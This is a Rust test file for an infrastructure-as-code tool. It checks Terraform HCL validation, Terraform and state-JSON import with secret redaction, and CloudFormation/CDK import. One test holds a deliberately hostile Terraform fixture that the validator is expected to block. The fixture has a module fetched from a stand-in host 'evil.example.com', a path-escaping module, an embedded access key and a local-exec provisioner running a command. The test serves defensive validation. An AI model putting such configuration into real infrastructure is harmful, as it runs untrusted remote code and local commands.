//! ECA-3 & ECA-4 tests for offline HCL validation, Terraform HCL/JSON import, and CloudFormation/CDK import.

use std::collections::BTreeMap;

use p2a_catalog::CatalogRegistry;
use p2a_iac::{
    generate_terraform_bundle, import_cloudformation_template, import_terraform_hcl,
    import_terraform_json, validate_hcl_files, HclSeverity,
};
use p2a_schema::parse_yaml;
use p2a_validator::ValidatorOptions;

const GOLDEN_AWS: &str = include_str!("../../../fixtures/schema/aws-workload-discovery.p2a.yaml");

#[test]
fn offline_hcl_validator_passes_generated_golden_and_blocks_threat_model_violations() {
    let doc = parse_yaml(GOLDEN_AWS)
        .ok()
        .unwrap_or_else(|| unreachable!());
    let catalog = CatalogRegistry::from_embedded()
        .ok()
        .unwrap_or_else(|| unreachable!());
    let bundle = generate_terraform_bundle(&doc, &catalog, None, ValidatorOptions::default())
        .ok()
        .unwrap_or_else(|| unreachable!());

    // Generated golden HCL MUST pass offline static validation cleanly.
    let ok_report = validate_hcl_files(&bundle.files);
    assert!(
        ok_report.valid,
        "generated golden HCL failed validation: {:?}",
        ok_report.diagnostics
    );
    assert!(!ok_report.files_hashes.is_empty());

    // Hostile HCL violating threat model §7.2 MUST be blocked!
    let mut hostile = BTreeMap::new();
    hostile.insert(
        "evil.tf".to_string(),
        r#"
terraform {
  backend "s3" {
    bucket = "remote-state"
  }
}

module "escape" {
  source = "../../outside"
}

module "remote" {
  source = "git::https://evil.example.com/mod.git"
}

resource "aws_instance" "bad" {
  ami = "ami-123"
  tags = {
    Key = "AKIAIOSFODNN7EXAMPLE"
  }
  provisioner "local-exec" {
    command = "whoami"
  }
}
"#
        .to_string(),
    );

    let bad_report = validate_hcl_files(&hostile);
    assert!(!bad_report.valid);
    let codes: Vec<&str> = bad_report
        .diagnostics
        .iter()
        .filter(|d| d.severity == HclSeverity::Error)
        .map(|d| d.code.as_str())
        .collect();
    assert!(codes.contains(&"IAC_REMOTE_BACKEND_BLOCKED"));
    assert!(codes.contains(&"IAC_MODULE_PATH_ESCAPE"));
    assert!(codes.contains(&"IAC_EXTERNAL_MODULE_BLOCKED"));
    assert!(codes.contains(&"IAC_SECRET_DETECTED"));
    assert!(codes.contains(&"IAC_PROVISIONER_BLOCKED"));
}

#[test]
fn terraform_hcl_and_json_importers_map_core_aws_preserve_unknowns_and_redact_sensitive_state() {
    let mut files = BTreeMap::new();
    files.insert(
        "main.tf".to_string(),
        r#"
resource "aws_vpc" "prod" {
  cidr_block = "10.0.0.0/16"
}
resource "aws_subnet" "priv" {
  vpc_id = aws_vpc.prod.id
}
resource "aws_db_instance" "orders" {
  subnet_id = aws_subnet.priv.id
  storage_encrypted = true
  multi_az = true
}
resource "aws_s3_bucket" "data" {
  bucket = "orders-archive"
}
resource "aws_lambda_function" "worker" {
  function_name = "orders-worker"
  environment = aws_s3_bucket.data.bucket
}
resource "custom_vendor_widget" "opaque1" {
  name = "mystery"
}
"#
        .to_string(),
    );

    let preview = import_terraform_hcl("orders-repo", &files);
    assert!(preview.requires_approval);
    assert_eq!(preview.mapped_count, 5);
    assert_eq!(preview.unknown_resources.len(), 1);
    assert!(preview
        .warnings
        .iter()
        .any(|w| w.code == "IAC_UNKNOWN_RESOURCE"));

    // Terraform show -json state import MUST redact sensitive_values
    let tf_state_json = r#"{
      "values": {
        "root_module": {
          "resources": [
            {
              "address": "aws_db_instance.orders",
              "type": "aws_db_instance",
              "name": "orders",
              "values": {
                "arn": "arn:aws:rds:us-east-1:123456789012:db:orders",
                "password": "SuperSecretDbPassword123!",
                "storage_encrypted": true,
                "multi_az": true
              },
              "sensitive_values": { "password": true }
            }
          ]
        }
      }
    }"#;
    let json_preview = import_terraform_json("state-snap", tf_state_json)
        .ok()
        .unwrap_or_else(|| unreachable!());
    let serialized = serde_json::to_string(&json_preview).unwrap_or_default();
    assert!(!serialized.contains("SuperSecretDbPassword123!"));
    assert!(serialized.contains("REDACTED_SENSITIVE_STATE"));
    assert_eq!(json_preview.mapped_count, 1);
}

#[test]
fn cloudformation_and_cdk_importer_preserves_depends_on_cdk_path_and_opaque_intrinsics() {
    let cfn = r#"
AWSTemplateFormatVersion: "2010-09-09"
Resources:
  ProdVpc:
    Type: AWS::EC2::VPC
    Metadata:
      aws:cdk:path: OrderStack/ProdVpc/Resource
    Properties:
      CidrBlock: 10.0.0.0/16
  OrdersDb:
    Type: AWS::RDS::DBInstance
    Properties:
      StorageEncrypted: true
      MultiAZ: true
      DBSubnetGroupName:
        Ref: ProdVpc
  OrdersFn:
    Type: AWS::Lambda::Function
    DependsOn: OrdersDb
    Properties:
      FunctionName:
        Fn::Sub: "${AWS::StackName}-orders"
  CustomMystery:
    Type: Custom::PartnerWidget
    Properties:
      Foo: Bar
"#;
    let preview = import_cloudformation_template("cdk-orders", cfn)
        .ok()
        .unwrap_or_else(|| unreachable!());
    assert_eq!(preview.source_kind, "cdk_cloudformation");
    assert!(preview.requires_approval);
    assert_eq!(preview.mapped_count, 3);
    assert_eq!(preview.unknown_resources.len(), 1);
    assert_eq!(preview.document.pages[0].topology.edges.len(), 1);
    let dumped = serde_json::to_string(&preview.document).unwrap_or_default();
    assert!(dumped.contains("OrderStack/ProdVpc/Resource"));
    assert!(dumped.contains("opaque_intrinsics"));
}
